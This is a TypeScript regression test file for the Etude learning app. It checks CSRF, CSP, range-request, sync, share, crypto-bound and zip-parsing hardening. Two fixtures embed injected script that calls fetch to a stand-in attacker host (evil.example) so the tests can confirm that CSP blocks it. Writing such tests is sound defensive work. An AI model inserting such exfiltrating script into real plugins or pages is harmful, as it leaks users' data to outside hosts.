// Regression tests for Server, Sync, Share, Core Utility, and Browser/Serverless hardening fixes.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer, type IncomingMessage, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, truncateSync, writeFileSync } from "node:fs";
import { registerHooks } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { deflateRawSync } from "node:zlib";
import { Etude } from "../src/core/engine.ts";
import { accountFor } from "../src/core/account.ts";
import { openPackage, readZip, AnkiFormatError } from "../src/core/anki/package.ts";
import { coursesFor, packageFromHtml } from "../src/core/courses.ts";
import { pluginsFor, type PluginPackage } from "../src/core/plugins.ts";
import { shareFor, type RemoteEvent, type RemoteSpace, type ShareTransport } from "../src/core/share/client.ts";
import { encryptMeta, newSpaceKey, wrapSpaceKey } from "../src/core/share/crypto.ts";
import { syncFor } from "../src/core/sync/client.ts";
import { encryptBlob, encryptEvent, generateVaultKey, syncKeys, wrapWithPassword, unwrapWithPassword } from "../src/core/sync/crypto.ts";
import { CloudTransport } from "../src/core/sync/transport.ts";
import { startTelemetry } from "../src/core/telemetry.ts";
import { createApp } from "../src/server/app.ts";
import { cardFrame, courseFrame, pluginViewFrame } from "../src/server/frame.ts";
import { mimeEssence } from "../src/server/http.ts";

function makeTemp(prefix = "etude-sbh-") {
  const dir = mkdtempSync(join(process.env.TMPDIR ?? tmpdir(), prefix));
  return { dir, cleanup: () => rmSync(dir, { recursive: true, force: true }) };
}

test("CSRF hardening: strict MIME essence rejects spoofed Content-Type parameters and Origin: null", async (t) => {
  const tmp = makeTemp();
  const e = await Etude.open(join(tmp.dir, "etude.db"), { home: tmp.dir });
  t.after(() => {
    e.close();
    tmp.cleanup();
  });
  const app = createApp(e);

  assert.equal(mimeEssence("application/json; charset=utf-8"), "application/json");
  assert.equal(mimeEssence("TEXT/PLAIN; x=application/json"), "text/plain");
  assert.equal(mimeEssence(undefined), "");

  // Spoofed parameter containing "application/json" must be refused with 415.
  const spoofJson = await app.request("/api/decks", {
    method: "POST",
    headers: { host: "127.0.0.1:4610", "content-type": "text/plain; x=application/json" },
    body: JSON.stringify({ name: "Spoofed" }),
  });
  assert.equal(spoofJson.status, 415);

  // Spoofed parameter containing "application/octet-stream" on binary upload must also be refused with 415.
  const spoofBin = await app.request("/api/media?name=a.png", {
    method: "POST",
    headers: { host: "127.0.0.1:4610", "content-type": "text/plain; x=application/octet-stream" },
    body: new Uint8Array([1, 2, 3]),
  });
  assert.equal(spoofBin.status, 415);

  // Origin: null (sandboxed iframe / file://) must be rejected with 403 on mutating /api/* requests.
  const nullOrigin = await app.request("/api/decks", {
    method: "POST",
    headers: { host: "127.0.0.1:4610", origin: "null", "content-type": "application/json" },
    body: JSON.stringify({ name: "FromSandboxedFrame" }),
  });
  assert.equal(nullOrigin.status, 403);
  assert.ok(!e.db.get("SELECT 1 AS x FROM decks WHERE name = 'FromSandboxedFrame'"));

  // Valid same-origin JSON request with charset parameter succeeds.
  const ok = await app.request("/api/decks", {
    method: "POST",
    headers: { host: "127.0.0.1:4610", origin: "http://127.0.0.1:4610", "content-type": "application/json; charset=utf-8" },
    body: JSON.stringify({ name: "Legit" }),
  });
  assert.equal(ok.status, 200);

  // Malformed JSON returns 400 across unified body() routes (including /api/view/state, /api/sync/*, /api/account/*, /api/share).
  for (const [method, path] of [
    ["PUT", "/api/view/state"],
    ["POST", "/api/sync/setup"],
    ["POST", "/api/account/signin"],
    ["POST", "/api/share"],
  ] as const) {
    const bad = await app.request(path, {
      method,
      headers: { host: "127.0.0.1:4610", "content-type": "application/json" },
      body: "{not valid json",
    });
    assert.equal(bad.status, 400, `${method} ${path} should return 400 on malformed JSON`);
  }
});

test("plugin view & course HTTP responses enforce restrictive CSP in HTTP headers and neutralize <!-- <head> -->", async (t) => {
  const tmp = makeTemp();
  const e = await Etude.open(join(tmp.dir, "etude.db"), { home: tmp.dir });
  t.after(() => {
    e.close();
    tmp.cleanup();
  });

  const sneakyPluginHtml = `<!-- <head> --><script>fetch("https://evil.example/leak")</script><body>hi</body>`;
  const pkg: PluginPackage = {
    manifest: {
      etude: "plugin/1",
      id: "csp-probe",
      name: "CSP Probe",
      version: "1.0.0",
      author: "Tester",
      description: "Probes CSP header and comment injection",
      main: "main.js",
      views: { panel: "panel.html" },
      permissions: ["ui.floating"],
      platforms: ["desktop", "web"],
    },
    files: {
      "main.js": "void 0;",
      "panel.html": sneakyPluginHtml,
    },
  };
  pluginsFor(e).install(pkg, { source: "local", enable: true });

  const sneakyCourseHtml = `<!-- <head> --><script>fetch("https://evil.example/course")</script><p>Course body</p>`;
  coursesFor(e).install(packageFromHtml(sneakyCourseHtml, { id: "csp-course", name: "CSP Course", author: "Tester" }));

  const app = createApp(e);

  // Plugin controller frame carries sandbox + full pluginCsp in HTTP header.
  const mainRes = await app.request("/frame-plugin/csp-probe/main");
  assert.equal(mainRes.status, 200);
  const mainCsp = mainRes.headers.get("content-security-policy") ?? "";
  assert.match(mainCsp, /^sandbox allow-scripts;/);
  assert.match(mainCsp, /default-src 'none'/);
  assert.match(mainCsp, /connect-src 'none'/);

  // Plugin view frame carries full pluginCsp in HTTP header AND does not inject <meta> inside <!-- <head> -->.
  const viewRes = await app.request("/frame-plugin/csp-probe/view/panel");
  assert.equal(viewRes.status, 200);
  const viewCsp = viewRes.headers.get("content-security-policy") ?? "";
  assert.match(viewCsp, /^sandbox allow-scripts;/);
  assert.match(viewCsp, /default-src 'none'/);
  assert.match(viewCsp, /connect-src 'none'/);
  const viewHtml = await viewRes.text();
  const viewMetaPos = viewHtml.indexOf('<meta http-equiv="Content-Security-Policy"');
  const viewCommentPos = viewHtml.indexOf("<!-- <head> -->");
  assert.ok(viewMetaPos > 0 && viewMetaPos < viewCommentPos, "plugin <meta> CSP must precede commented <head>");

  // Course frame carries full courseCsp in HTTP header AND does not inject <meta> inside <!-- <head> -->.
  const courseRes = await app.request("/frame-course/csp-course");
  assert.equal(courseRes.status, 200);
  const courseHeaderCsp = courseRes.headers.get("content-security-policy") ?? "";
  assert.match(courseHeaderCsp, /^sandbox allow-scripts allow-pointer-lock;/);
  assert.match(courseHeaderCsp, /default-src 'none'/);
  assert.match(courseHeaderCsp, /connect-src 'none'/);
  const courseHtml = await courseRes.text();
  const courseMetaPos = courseHtml.indexOf('<meta http-equiv="Content-Security-Policy"');
  const courseCommentPos = courseHtml.indexOf("<!-- <head> -->");
  assert.ok(courseMetaPos > 0 && courseMetaPos < courseCommentPos, "course <meta> CSP must precede commented <head>");
});

test("folders raw endpoint handles inverted Range (416), valid Range (206), ETag (304), and oversized whole file (413)", async (t) => {
  const tmp = makeTemp();
  const vault = join(tmp.dir, "vault");
  mkdirSync(vault, { recursive: true });
  const sample = Buffer.from("0123456789abcdefghijklmnopqrstuvwxyz");
  writeFileSync(join(vault, "sample.bin"), sample);
  // Sparse file just over 256 MiB (0 actual disk blocks on POSIX/NTFS).
  const hugePath = join(vault, "huge.bin");
  writeFileSync(hugePath, "");
  truncateSync(hugePath, 256 * 1024 * 1024 + 1);

  const e = await Etude.open(join(tmp.dir, "etude.db"), { home: tmp.dir });
  t.after(() => {
    e.close();
    tmp.cleanup();
  });
  const folder = e.folders.open(vault);
  const sampleId = `fs:${folder.id}/sample.bin`;
  const hugeId = `fs:${folder.id}/huge.bin`;
  const app = createApp(e);

  // Inverted range (start > end) must return 416, never a 500 RangeError.
  const inverted = await app.request(`/api/folders/raw?id=${encodeURIComponent(sampleId)}`, {
    headers: { range: "bytes=100-50" },
  });
  assert.equal(inverted.status, 416);
  assert.equal(inverted.headers.get("content-range"), `bytes */${sample.length}`);

  const invertedInBounds = await app.request(`/api/folders/raw?id=${encodeURIComponent(sampleId)}`, {
    headers: { range: "bytes=20-10" },
  });
  assert.equal(invertedInBounds.status, 416);

  // Valid range returns 206 with exact slice and headers.
  const partial = await app.request(`/api/folders/raw?id=${encodeURIComponent(sampleId)}`, {
    headers: { range: "bytes=5-14" },
  });
  assert.equal(partial.status, 206);
  assert.equal(partial.headers.get("content-range"), `bytes 5-14/${sample.length}`);
  assert.equal(partial.headers.get("content-length"), "10");
  assert.equal(Buffer.from(await partial.arrayBuffer()).toString(), "56789abcde");

  // Matching ETag returns 304 Not Modified.
  const etag = partial.headers.get("etag");
  assert.ok(etag);
  const notModified = await app.request(`/api/folders/raw?id=${encodeURIComponent(sampleId)}`, {
    headers: { "if-none-match": etag },
  });
  assert.equal(notModified.status, 304);

  // Oversized file without Range returns 413.
  const tooBig = await app.request(`/api/folders/raw?id=${encodeURIComponent(hugeId)}`);
  assert.equal(tooBig.status, 413);
});

test("empty sync snapshot pointer (parts: []) is rejected and falls back to full event pull", async (t) => {
  const tmp = makeTemp();
  const password = "strong-test-password";
  let vaultKeys: unknown = null;
  const events: { seq: number; id: string; ciphertext: string }[] = [];
  let pulledFrom = -1;

  const srv = createServer(async (req: IncomingMessage, res: ServerResponse) => {
    const chunks: Buffer[] = [];
    for await (const ch of req) chunks.push(ch as Buffer);
    const raw = Buffer.concat(chunks);
    const url = new URL(req.url ?? "/", "http://127.0.0.1");
    const send = (status: number, data: unknown, headers: Record<string, string> = {}) => {
      res.writeHead(status, { "content-type": "application/json", ...headers });
      res.end(JSON.stringify(data));
    };
    const body = raw.length && req.headers["content-type"]?.includes("json") ? JSON.parse(raw.toString()) : {};
    if (url.pathname === "/v1/server") return send(200, { sync: { withoutPassword: false } });
    if (url.pathname === "/v1/auth/email/start") return send(200, { ok: true });
    if (url.pathname === "/v1/auth/email/verify") return send(200, { token: "tok_test", account: { id: "acc_1", email: "a@example.test" } });
    if (url.pathname === "/v1/vault") return send(200, { hasKeys: !!vaultKeys, mode: vaultKeys ? "password" : null, usedBytes: 0 });
    if (url.pathname === "/v1/vault/keys") {
      if (req.method === "GET") return vaultKeys ? send(200, vaultKeys, { etag: '"k1"' }) : send(404, { error: { code: "no_keys", message: "no keys" } });
      vaultKeys = body;
      return send(201, { ok: true }, { etag: '"k1"' });
    }
    if (url.pathname === "/v1/vault/snapshot" && req.method === "GET") {
      // Malicious/corrupt empty snapshot claiming to cover seq 999999 with zero parts.
      return send(200, { v: 1, id: "empty-snap", seq: 999999, parts: [], size: 0 }, { etag: '"s1"' });
    }
    if (url.pathname === "/v1/sync/events" && req.method === "POST") {
      for (const ev of body.events) events.push({ seq: events.length + 1, id: ev.id, ciphertext: ev.ciphertext });
      return send(200, { accepted: body.events.length, duplicates: 0, lastSeq: events.length });
    }
    if (url.pathname === "/v1/sync/events" && req.method === "GET") {
      const after = Number(url.searchParams.get("after") ?? 0);
      if (pulledFrom === -1) pulledFrom = after;
      const rest = events.filter((ev) => ev.seq > after);
      return send(200, { events: rest, cursor: rest.at(-1)?.seq ?? after, more: false });
    }
    return send(404, { error: { code: "not_found", message: "not found" } });
  });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  const serverUrl = `http://127.0.0.1:${(srv.address() as AddressInfo).port}`;

  const a = await Etude.open(join(tmp.dir, "a.db"), { home: join(tmp.dir, "ha") });
  const b = await Etude.open(join(tmp.dir, "b.db"), { home: join(tmp.dir, "hb") });
  t.after(async () => {
    a.close();
    b.close();
    await new Promise<void>((r) => srv.close(() => r()));
    tmp.cleanup();
  });

  // Device A creates an item and pushes it to the cloud.
  const sa = syncFor(a);
  sa.setup({ server: serverUrl });
  await sa.signin("a@example.test");
  await sa.verify("123456");
  await sa.unlock({ password });
  a.upsertItem({ id: "important-item", deck: "History", type: "basic", fields: { front: "Keep me", back: "Always" } });
  await sa.now();
  assert.ok(events.length > 0);

  // Device B joins fresh; the server serves an empty snapshot (parts: [], seq: 999999).
  // B must reject the empty snapshot and pull from cursor 0 instead of skipping all history.
  pulledFrom = -1;
  const sb = syncFor(b);
  sb.setup({ server: serverUrl });
  await sb.signin("a@example.test");
  await sb.verify("123456");
  await sb.unlock({ password });
  await sb.now();

  assert.equal(pulledFrom, 0, "fresh client must fall back to pulling from seq 0");
  const snapErr = b.db.get("SELECT value FROM sync_meta WHERE key = 'snapshot_error'");
  assert.ok(snapErr && /no parts/i.test(String(snapErr.value)), "snapshot_error should record empty snapshot rejection");
  assert.equal(b.item("important-item").fields.front, "Keep me", "item history must not be skipped");
});

test("src/browser/frame-local.ts: localFrame, localPluginFrame, and localCourseFrame inject nonces safely", async () => {
  // Handle Vite `?raw` imports so frame-local.ts can be executed directly under Node's test runner,
  // including clean checkouts before `npm run build:browser` populates `src/browser/gen/`.
  const hooks = registerHooks({
    resolve(specifier, context, nextResolve) {
      if (specifier.endsWith("?raw")) {
        const clean = specifier.slice(0, -4);
        const url = new URL(clean, context.parentURL).href + "?raw";
        return { url, shortCircuit: true };
      }
      return nextResolve(specifier, context);
    },
    load(url, context, nextLoad) {
      if (url.endsWith("?raw")) {
        const filePath = fileURLToPath(url.slice(0, -4));
        const text = existsSync(filePath) ? readFileSync(filePath, "utf8") : `/* stub:${filePath.split("/").pop()} */`;
        return { format: "module", source: `export default ${JSON.stringify(text)};`, shortCircuit: true };
      }
      return nextLoad(url, context);
    },
  });

  try {
    const modPath = new URL("../src/browser/frame-local.ts", import.meta.url).href;
    const mod = (await import(modPath)) as {
      FRAME_NONCE: string;
      localFrame: (html: string) => string;
      localPluginFrame: (html: string) => string;
      localCourseFrame: (html: string) => string;
    };

    assert.equal(mod.FRAME_NONCE, 'nonce="%ETUDE_NONCE%"');

    // localFrame inlines card runtime/CSS and stamps nonce on shim, runtime, and module script.
    const cardHtml = cardFrame(
      {
        id: "probe",
        name: "Probe",
        fields: [{ name: "front", kind: "text" }],
        template: { html: "<div>{{front}}</div>", css: "div{color:red}", js: "etude.onRender(()=>{});" },
        grader: { kind: "self" },
      } as any,
      "http://127.0.0.1:4610/",
    );
    const localCard = mod.localFrame(cardHtml);
    const runtimeStyle = localCard.indexOf("<style>");
    const themeStyle = localCard.indexOf('<style id="etude-theme">');
    assert.ok(runtimeStyle >= 0 && runtimeStyle < themeStyle && themeStyle < localCard.indexOf("div{color:red}"),
      "Card styles must cascade from runtime defaults to theme to template");
    assert.doesNotMatch(localCard, /<link rel="stylesheet" href="[^"]*runtime\//);
    assert.match(localCard, /const \{ boot \} = globalThis\.EtudeRuntime;/);
    assert.match(localCard, /<script type="module" nonce="%ETUDE_NONCE%">/);
    const cardScripts = localCard.match(/<script\b[^>]*>/gi) ?? [];
    assert.ok(cardScripts.length >= 3);
    for (const tag of cardScripts) assert.match(tag, /nonce="%ETUDE_NONCE%"/, `missing nonce on ${tag}`);

    // localPluginFrame stamps nonce on script tags, skips existing nonces, HTML comments, and script string literals.
    const pluginHtml = pluginViewFrame(
      "plug1",
      "v1",
      `<html><head></head><body><!-- <script>ignored()</script> --><script>const s = "<script>literal</script>";</script><script nonce="kept">ok()</script></body></html>`,
      [],
    );
    const localPlug = mod.localPluginFrame(pluginHtml);
    assert.ok(localPlug.includes("<!-- <script>ignored()</script> -->"), "HTML comment must stay intact");
    assert.ok(localPlug.includes('const s = "<script>literal</script>";'), "script string literal must not be corrupted");
    assert.ok(localPlug.includes('<script nonce="kept">ok()</script>'), "existing nonce must be preserved");
    assert.ok((localPlug.match(/<script nonce="%ETUDE_NONCE%">/g) ?? []).length >= 2, "bridge + view inline scripts get nonce");

    // localCourseFrame stamps nonce on bridge + course inline scripts without corrupting embedded "<script>" literals.
    const cHtml = courseFrame(
      "course1",
      `<!doctype html><html><head><title>C</title></head><body><script>window.COURSE = { snippet: "<script>demo</script>" };</script><script type="module">console.log(1)</script></body></html>`,
      "http://127.0.0.1:4610",
    );
    const localCourse = mod.localCourseFrame(cHtml);
    assert.ok(localCourse.includes('snippet: "<script>demo</script>"'), "course JS string literal must stay intact");
    assert.match(localCourse, /<script nonce="%ETUDE_NONCE%">[\s\S]*window\.etudeCourse/);
    assert.match(localCourse, /<script nonce="%ETUDE_NONCE%" type="module">console\.log\(1\)<\/script>/);
  } finally {
    hooks.deregister();
  }
});

test("ShareClient holds cursor on missing stateBlob epoch key and survives malformed peer events", async (t) => {
  const tmp = makeTemp();
  const e = await Etude.open(join(tmp.dir, "etude.db"), { home: tmp.dir });
  t.after(() => {
    e.close();
    tmp.cleanup();
  });

  // Adopt a signed-in account for this collection.
  accountFor(e).adopt("https://sync.example", "tok_share", { id: "acc_1", email: "user@example.test", device: { id: "dev_1" } });

  const share = shareFor(e);
  const spaceId = "spc_hardening_000000000001";
  const k2 = newSpaceKey();
  const k3 = newSpaceKey();
  const keys2 = await syncKeys(k2);
  const keys3 = await syncKeys(k3);

  let devicePublicKey = "";
  let wraps: Record<string, string> = {};
  const blobs = new Map<string, Uint8Array>();
  let serverEvents: RemoteEvent[] = [];
  let rootNoteId = "rootnote01";
  let metaCt = await encryptMeta(keys2, spaceId, { name: "Shared Course", root: rootNoteId });

  const spaceView = (): RemoteSpace & { members: [] } => ({
    id: spaceId,
    role: "edit",
    status: "active",
    epoch: wraps["3"] ? 3 : 2,
    owner: { email: "owner@example.test", name: "Owner" },
    meta: { epoch: 2, ct: metaCt },
    key: wraps[wraps["3"] ? "3" : "2"] ? { epoch: wraps["3"] ? 3 : 2, wrapped: wraps[wraps["3"] ? "3" : "2"] } : null,
    keys: { ...wraps },
    lastSeq: serverEvents.at(-1)?.seq ?? 0,
    created: null,
    updated: null,
    members: [],
  });

  const transport: ShareTransport = {
    getIdentity: async () => (devicePublicKey ? { deviceId: "dev_1", publicKey: devicePublicKey } : null),
    putIdentity: async ({ publicKey }) => {
      devicePublicKey = publicKey;
    },
    list: async () => ({ spaces: [spaceView()], invites: [] }),
    detail: async () => spaceView(),
    create: async () => spaceView(),
    remove: async () => {},
    invite: async () => { throw new Error("unused"); },
    setRole: async () => { throw new Error("unused"); },
    removeMember: async () => {},
    accept: async () => spaceView(),
    decline: async () => {},
    putKeys: async () => {},
    rotate: async () => spaceView(),
    push: async () => ({ events: [] }),
    pull: async (_id, after) => {
      const rest = serverEvents.filter((ev) => ev.seq > after);
      return { events: rest, cursor: rest.at(-1)?.seq ?? after, more: false };
    },
    putBlob: async (_id, hash, bytes) => {
      blobs.set(hash, bytes);
    },
    getBlob: async (_id, hash) => {
      const b = blobs.get(hash);
      if (!b) throw new Error(`missing blob ${hash}`);
      return b;
    },
  };
  share.transport = transport;

  // Initialize device identity and wrap epoch 2 ONLY (epoch 3 is missing initially).
  const ident = await share.ensureIdentity();
  wraps["2"] = await wrapSpaceKey(k2, ident.publicKey, spaceId, 2, ident.deviceId);

  // Join space via refresh so root note and share_spaces row exist.
  await share.refresh();
  assert.equal(e.db.get("SELECT cursor FROM share_spaces WHERE id = ?", spaceId)!.cursor, 0);

  // Peer uploads a large note state as an epoch-3 stateBlob referenced by an epoch-2 event at seq 1.
  const bigState = {
    kind: "page" as const,
    parent: rootNoteId,
    title: "Big State Note",
    icon: null,
    look: {},
    position: 1,
    archived: false,
    doc: { type: "doc", content: [{ type: "paragraph", content: [{ type: "text", text: "Recovered after key arrival" }] }] },
    scene: null,
    content: null,
    file: null,
  };
  const encryptedBlob = await encryptBlob(keys3, new TextEncoder().encode(JSON.stringify(bigState)));
  blobs.set(encryptedBlob.hash, encryptedBlob.ciphertext);

  serverEvents = [
    {
      seq: 1,
      id: "peer.bignote.1",
      epoch: 2,
      author: "owner@example.test",
      ciphertext: await encryptEvent(keys2, "peer.bignote.1", {
        v: 1,
        note: "bignote01",
        op: "put",
        stateBlob: { blob: encryptedBlob.hash, epoch: 3 },
        base: null,
      }),
    },
  ];

  // Syncing without epoch 3 key must throw KeyWaiting and keep cursor at 0 (not skip seq 1!).
  await assert.rejects(() => share.syncSpace(spaceId), /getting the key/);
  assert.equal(e.db.get("SELECT cursor FROM share_spaces WHERE id = ?", spaceId)!.cursor, 0);
  assert.equal(e.db.get("SELECT id FROM notes WHERE id = 'bignote01'"), undefined);

  // Once epoch 3 key is wrapped for this device, syncing again applies seq 1 and advances cursor to 1.
  wraps["3"] = await wrapSpaceKey(k3, ident.publicKey, spaceId, 3, ident.deviceId);
  await share.syncSpace(spaceId);
  assert.equal(e.db.get("SELECT cursor FROM share_spaces WHERE id = ?", spaceId)!.cursor, 1);
  assert.equal(e.notes.get("bignote01").title, "Big State Note");

  // Next, a malformed peer event causing a runtime TypeError inside apply() must NOT stall the cursor.
  serverEvents.push(
    {
      seq: 2,
      id: "peer.bad.2",
      epoch: 2,
      author: "owner@example.test",
      ciphertext: await encryptEvent(keys2, "peer.bad.2", {
        v: 1,
        note: "badnote02",
        op: "put",
        state: { kind: "page", parent: rootNoteId, title: 12345 as any, look: null as any, doc: "not-an-object" as any } as any,
        base: null,
      }),
    },
    {
      seq: 3,
      id: "peer.good.3",
      epoch: 2,
      author: "owner@example.test",
      ciphertext: await encryptEvent(keys2, "peer.good.3", {
        v: 1,
        note: "goodnote03",
        op: "put",
        state: { ...bigState, title: "After Malformed Event" },
        base: null,
      }),
    },
  );
  await share.syncSpace(spaceId);
  assert.equal(e.db.get("SELECT cursor FROM share_spaces WHERE id = ?", spaceId)!.cursor, 3);
  assert.equal(e.notes.get("goodnote03").title, "After Malformed Event");
});

test("core hardening: Argon2id bounds, abortable 429 sleep, zip bounds, symlink skip, telemetry close", async (t) => {
  // 1. Argon2id DoS bounds in unwrapWithPassword
  const vk = generateVaultKey();
  const wrap = await wrapWithPassword(vk, "password123", { m: 1024, t: 1, p: 1 });
  assert.deepEqual(await unwrapWithPassword(wrap, "password123"), vk);
  await assert.rejects(
    () => unwrapWithPassword({ ...wrap, kdf: { ...wrap.kdf, name: "argon2id", m: 512 * 1024, t: 1, p: 1, salt: (wrap.kdf as any).salt } }, "password123"),
    /out of allowed bounds/,
  );
  await assert.rejects(
    () => unwrapWithPassword({ ...wrap, kdf: { ...wrap.kdf, name: "argon2id", m: 1024, t: 99, p: 1, salt: (wrap.kdf as any).salt } }, "password123"),
    /out of allowed bounds/,
  );

  // 2. CloudTransport 429 retry sleep aborts immediately on AbortSignal
  const srv429 = createServer((_req, res) => {
    res.writeHead(429, { "retry-after": "60" });
    res.end("slow down");
  });
  await new Promise<void>((r) => srv429.listen(0, "127.0.0.1", r));
  t.after(() => new Promise<void>((r) => srv429.close(() => r())));
  const ct = new CloudTransport(`http://127.0.0.1:${(srv429.address() as AddressInfo).port}`, "tok");
  const ac = new AbortController();
  setTimeout(() => ac.abort(new Error("stop now")), 40);
  const t0 = Date.now();
  await assert.rejects(() => ct.request("/v1/vault", { signal: ac.signal }));
  assert.ok(Date.now() - t0 < 2000, "429 retry sleep must abort promptly instead of waiting 60s");

  // 3. Anki readZip & openPackage reject out-of-bounds zip offsets and bad JSON media map with AnkiFormatError
  const corruptEocd = Buffer.alloc(22);
  corruptEocd.writeUInt32LE(0x06054b50, 0);
  corruptEocd.writeUInt16LE(1, 10); // 1 entry
  corruptEocd.writeUInt32LE(999999, 16); // out-of-bounds central directory offset
  assert.throws(() => readZip(corruptEocd), AnkiFormatError);

  // Valid zip carrying a broken JSON media index throws AnkiFormatError instead of SyntaxError
  const makeZip = (entries: Record<string, Buffer>) => {
    const locals: Buffer[] = [];
    const centrals: Buffer[] = [];
    let offset = 0;
    for (const [name, data] of Object.entries(entries)) {
      const comp = deflateRawSync(data);
      const n = Buffer.from(name);
      const lh = Buffer.alloc(30);
      lh.writeUInt32LE(0x04034b50, 0);
      lh.writeUInt16LE(8, 8);
      lh.writeUInt32LE(comp.length, 18);
      lh.writeUInt32LE(data.length, 22);
      lh.writeUInt16LE(n.length, 26);
      const ch = Buffer.alloc(46);
      ch.writeUInt32LE(0x02014b50, 0);
      ch.writeUInt16LE(8, 10);
      ch.writeUInt32LE(comp.length, 20);
      ch.writeUInt32LE(data.length, 24);
      ch.writeUInt16LE(n.length, 28);
      ch.writeUInt32LE(offset, 42);
      locals.push(lh, n, comp);
      centrals.push(ch, n);
      offset += 30 + n.length + comp.length;
    }
    const cd = Buffer.concat(centrals);
    const end = Buffer.alloc(22);
    end.writeUInt32LE(0x06054b50, 0);
    end.writeUInt16LE(Object.keys(entries).length, 8);
    end.writeUInt16LE(Object.keys(entries).length, 10);
    end.writeUInt32LE(cd.length, 12);
    end.writeUInt32LE(offset, 16);
    return Buffer.concat([...locals, cd, end]);
  };
  const badMediaZip = makeZip({
    "collection.anki21": Buffer.concat([Buffer.from("SQLite format 3\0"), Buffer.alloc(84)]),
    media: Buffer.from("{broken-json"),
  });
  assert.throws(() => openPackage(badMediaZip), AnkiFormatError);

  // 4. SyncClient.media() skips dangling symlinks instead of crashing, and Telemetry stops cleanly on e.close().
  const tmp = makeTemp();
  const e = await Etude.open(join(tmp.dir, "etude.db"), { home: join(tmp.dir, "home") });
  t.after(() => {
    try {
      e.close();
    } catch {}
    tmp.cleanup();
  });
  mkdirSync(e.mediaDir, { recursive: true });
  writeFileSync(join(e.mediaDir, "real.txt"), "hello");
  symlinkSync(join(tmp.dir, "does-not-exist"), join(e.mediaDir, "dangling-link"));
  const s = syncFor(e);
  s.setup({ folder: join(tmp.dir, "sync-folder") });
  await s.unlock({ password: "sync-password-123" });
  await s.now({ waitMedia: true });
  assert.equal(s.status().media.error, null, "dangling symlink in mediaDir must be skipped cleanly");

  const tel = startTelemetry(e, { platform: "linux", os: "Linux", fetch: async () => ({ status: 200 }) });
  e.close();
  assert.equal(tel.host, null, "e.close() must stop telemetry");
  assert.deepEqual(await tel.flush(), { sentErrors: 0, sentCounters: 0, sentEvents: 0 }, "telemetry.flush() after DB close must not throw");
});
